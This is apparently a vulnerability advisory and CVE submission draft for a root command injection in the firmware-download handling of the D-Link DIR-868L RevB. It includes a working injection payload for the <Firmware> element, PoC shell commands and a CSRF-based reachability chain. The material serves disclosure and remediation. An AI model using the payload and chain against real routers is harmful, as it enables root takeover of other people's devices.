# [CVE-TBD] D-Link DIR-868L RevB 2.05B02 OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DIR-868L RevB
- Version or Commit: 2.05B02
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in D-Link DIR-868L (RevB) firmware v2.05B02. The HNAP action StartFirmwareDownload is implemented by /etc/templates/hnap/StartFirmwareDownload.php through the cgibin ShellPath mechanism, which writes a per-action shell script that cgibin then runs as root via system("sh <ShellPath>.sh > /dev/console"). The template builds its wget command lines by concatenating the firmware URL unquoted and unescaped: "fwsize=`wget -s <url> 2>/dev/null | grep 'Content length' | cut -d ':' -f 2`" and "wget -T 20 -O <path> <url>". The URL is taken from /runtime/firmware/FWDownloadUrl, which /etc/events/checkfw.sh fills verbatim from the <Firmware> element of a plaintext HTTP firmware-information document fetched from /runtime/device/fwinfosrv (factory value wrpd.dlink.com); there is no URL parsing, no character validation and no transport security. An attacker who controls the plaintext HTTP path between the device and its update server (DNS spoofing, on-path manipulation, or a malicious mirror) can therefore place shell metacharacters in the <Firmware> element and obtain root command execution when the firmware check or upgrade action runs. Reproduction: a fake firmware-information server returning "<Firmware>http://127.0.0.1:18098/fw.bin`touch${IFS}/tmp/pwned`;echo</Firmware>" as its first matching line causes the device's own checkfw.sh to write that exact string into /runtime/firmware/FWDownloadUrl, and executing the template's own statement built from that runtime value creates /tmp/pwned as root. The HNAP action requires authentication, but this firmware implements no CSRF token anywhere (a recursive search for csrf or xsrf over the etc and htdocs trees returns nothing) and writes its session cookie from client-side JavaScript with only path=/ and neither HttpOnly nor SameSite (htdocs/web/js/postxml.js line 104); HNAP's 401 response is independent of the Referer header, so there is no origin check to defeat, and CVE-2018-10957 documents CSRF on this model. An administrator can therefore be induced to trigger the action from a malicious page, which combined with control of the plaintext update path yields root command execution. Impact: arbitrary command execution as root. Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H (7.1). Countermeasures: validate the <Firmware> value in checkfw.sh against a strict URL allow-list, shell-quote the URL instead of concatenating it into a shell statement, and fetch firmware metadata and images over HTTPS with certificate validation. Relationship to prior art disclosed proactively: this issue is in the same family as CVE-2018-19987 and CVE-2018-19988 (HNAP ShellPath injection) and shares the component class and sink type of CVE-2026-110536 (cgibin system(), argument SOAPACTION), but the injection parameter and the data source differ. CVE-2026-110536 injects through an HTTP request header, whereas here the value originates from an external network response that the device fetches itself; the remediation points also differ (HNAP dispatcher argument filtering versus firmware-URL handling and transport security). In a survey of all 183 HNAP templates, 75 write ShellPath and 17 interpolate a PHP variable, but only three are reachable with attacker-influenced data, and this is the only one driven by an external network response rather than a request header or body. A CNA may reasonably decide to merge this report with CVE-2026-110536; the distinctions above are provided so that decision can be made on the merits.
```

---

## Technical Disclosure

# CVE-TBD: D-Link DIR-868L HNAP StartFirmwareDownload Firmware-URL OS Command Injection

## Summary

In D-Link DIR-868L RevB firmware 2.05B02, the HNAP action
`StartFirmwareDownload` generates a shell script that fetches firmware metadata
and downloads a firmware image, embedding the firmware URL **unquoted** into
the command line. That URL is taken verbatim from the `<Firmware>` element of a
**plaintext HTTP** response served by the configured update server. An attacker
who controls the plaintext path between the device and its update server can
therefore inject shell metacharacters and execute arbitrary commands as
**root** when the firmware check/upgrade path runs.

## Affected Product

- Vendor: D-Link
- Product: DIR-868L (hardware revision RevB)
- Firmware: **2.05B02** (`DIR868L_B1_FW205b02_WW.bin`, build 2016-11-11)
- Firmware SHA-256: `545809e9851f26ea349a1681fbff4b1516b1af48d7364ac45b7016c901bdbaa8`
- Components: `htdocs/cgibin` (HNAP handler),
 `etc/templates/hnap/StartFirmwareDownload.php` (ShellPath template),
 `etc/events/checkfw.sh` (firmware-info fetch)

## Vulnerability Type / CWE

- **CWE-78**: OS Command Injection
- Secondary: CWE-77

## Root Cause

### 1. The source: a plaintext HTTP firmware-info document

`etc/events/checkfw.sh` queries `/runtime/device/fwinfosrv`
(factory value `wrpd.dlink.com`) and extracts the download URL with a
grep/sed pipeline, then stores it without validation:

```sh
FWDownloadUrl=`grep Firmware /tmp/fwinfo.xml | sed -r 's/.*<Firmware>//' | sed -r 's/<\/Firmware>.*//'`
xmldbc -s /runtime/firmware/FWDownloadUrl $FWDownloadUrl
```

There is no character validation, no URL parsing, and no transport security
(the query is plain HTTP).

### 2. The sink: the HNAP ShellPath template

cgibin implements HNAP actions by writing a per-action shell script
(`<ShellPath>.sh`) from a template and then running it with
`system("sh <ShellPath>.sh > /dev/console")`. The template for
`StartFirmwareDownload` interpolates the URL directly:

`etc/templates/hnap/StartFirmwareDownload.php`

```php
fwrite("a", $ShellPath,
 "fwsize=`wget -s ".$fw_download_url." 2>/dev/null | grep 'Content length' | cut -d ':' -f 2`\n"); // line 90
...
fwrite("a", $ShellPath,
 "wget -T 20 -O ".$fw_path." ".$fw_download_url." > /dev/console \n"); // line 96
```

The URL is concatenated **unquoted and unescaped**. Because cgibin runs as
root, the generated script runs as root.

Note that this template is the only ShellPath write site in the entire HNAP
template set (183 templates inspected; 75 write ShellPath; 17 interpolate a PHP
variable) whose value is driven by an **external network response** rather than
by request headers or request bodies.

## Proof of Concept (non-destructive)

The PoC writes an empty marker file under `/tmp`; it does not modify
configuration, flash firmware, or install persistence. It runs inside a
rehosted root filesystem (`$R`), not against production hardware.

### Part 1 — establish the source

A fake firmware-info server returns a document whose first line is the
`<Firmware>` element (the device's `grep Firmware` is unanchored, so the element
must be the first matching line):

```html
<Firmware>http://127.0.0.1:18098/fw.bin`touch${IFS}/tmp/FWURL_PWNED`;echo</Firmware>
<Major>9</Major><Minor>99</Minor><Date>2026-10-17</Date>
```

Then point the device at it and run the real fetch script:

```sh
mkdir -p $R/var/etc
printf 'nameserver 127.0.0.1\n' > $R/var/etc/resolv.conf
chroot $R /usr/sbin/xmldbc -s /runtime/device/fwinfosrv 127.0.0.1:18098
chroot $R /usr/sbin/xmldbc -s /runtime/device/fwinfopath /
chroot $R /bin/sh /etc/events/checkfw.sh

chroot $R /usr/sbin/xmldbc -g /runtime/firmware/FWDownloadUrl
# -> http://127.0.0.1:18098/fw.bin`touch${IFS}/tmp/FWURL_PWNED`;echo
```

The payload reaches the runtime variable verbatim.

### Part 2 — execute the template's own statement

The real template also performs an actual firmware download, so the PoC
reproduces the template's exact statement from the device's own runtime value
rather than letting a download happen:

```sh
URL=`chroot $R /usr/sbin/xmldbc -g /runtime/firmware/FWDownloadUrl`
printf '#!/bin/sh\nfwsize=`wget -s %s 2>/dev/null | grep "Content length" | cut -d ":" -f 2`\n' "$URL" > /tmp/poc_shell.sh
chroot $R /bin/sh /tmp/poc_shell.sh
ls -l $R/var/tmp/FWURL_PWNED # created -> root command execution
```

### Expected vs observed

| Step | Benign value | Payload |
|---|---|---|
| `FWDownloadUrl` | `http://host/fw.bin` | `http://127.0.0.1:18098/fw.bin`touch${IFS}/tmp/FWURL_PWNED`;echo` |
| Generated shell line | `fwsize=`wget -s http://host/fw.bin ... | same, with the injection appended |
| Marker file | absent | **present** |

### Reachability (authentication caveat)

The HNAP action itself requires authentication. However this device implements
**no CSRF token anywhere** (`grep -riE "csrf|xsrf"` over `etc/` and `htdocs/`
returns nothing) and its session cookie is written by client-side JavaScript
with only `path=/` — no `HttpOnly`, no `SameSite`
(`htdocs/web/js/postxml.js:104`). HNAP's `401` is independent of the `Referer`
header (verified with no Referer, a foreign Referer, and a local Referer — all
return 401), i.e. there is no origin check to defeat. CVE-2018-10957 documents
CSRF on this model. Consequently an administrator can be induced to trigger the
action from a malicious page; combined with control of the plaintext update
path this yields root execution.

## Impact

- **Arbitrary command execution as root** once the path to the update server is
 controlled and the upgrade/check action runs.
- Attack chain: DNS spoofing / on-path manipulation of the plaintext HTTP
 firmware-info response, plus (at most) inducing an administrator to trigger
 the firmware check.

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H (7.1)
```

Rationale: the attacker must be able to manipulate the plaintext update path
(`AC:H`), and the privileged action must be triggered (`UI:R`); once those hold,
the result is root command execution (`C/I/A:H`), no credentials (`PR:N`).

## Discovery

Vendor notified: **pending**.

## Prior art / novelty discussion (disclosed proactively)

This finding sits in a family with several public records. The differences are
stated explicitly so a CNA can judge overlap.

| Record | Relationship |
|---|---|
| **CVE-2018-19987** — `SetAccessPointMode.php`, `IsAccessPoint` | Same family (HNAP ShellPath), **different template and parameter** |
| **CVE-2018-19988** — `SetClientInfoDemo.php`, `AudioMute`/`AudioEnable` | Same family, **different template and parameter**; its public description requires bypassing wget options with a single quote, whereas this template's insertion point is **not quoted at all**, so no such bypass is needed |
| **CVE-2026-110536** — `cgibin`system()`, argument **`SOAPACTION`**, CVSS 10.0, public PoC (2026-10-14) | **Same component class and same sink type**, but a **different injection parameter and a different data source**: SOAPAction is an HTTP request header, whereas this issue is driven by an external network response. The remediation point also differs (HNAP dispatcher argument filtering vs. firmware-URL handling / transport security). |
| CVE-2025-63932 — DIR-868L **A1**, unfiltered `SOAPAction` | Different hardware revision and different parameter |

The distinguishing property is the data source: in a survey of all 183 HNAP
templates, the three other injectable sites are all driven by request headers or
request bodies, while this one is the only site driven by an **external network
response**, and it is independently fixable.

**This issue should not be presented as an entirely new class of defect.** A CNA
may reasonably decide to merge it with CVE-2026-110536; the technical
distinctions above are provided so that decision can be made on the merits.

## Remediation advice

1. Validate the `<Firmware>` value in `checkfw.sh`: accept only a well-formed
 URL with an allow-listed scheme/host and reject shell metacharacters.
2. Shell-quote the URL when generating the ShellPath script, or avoid building
 shell statements from runtime values.
3. Fetch firmware metadata and images over **HTTPS with certificate
 validation**, which removes the plaintext-HTTP manipulation path entirely.

## Repository layout

```
.
├── README.md this document
├── poc/
│ ├── README.md how to run the PoCs
│ ├── poc_part1_source.sh establishes the tainted source
│ └── poc_part2_rce.sh executes the template statement
└── evidence/
 ├── rce_transcript.txt end-to-end reproduction transcript
 ├── checkfw.sh annotated source
 └── StartFirmwareDownload.php annotated template
```

## Proof of Concept

See the poc file(s) in this directory.
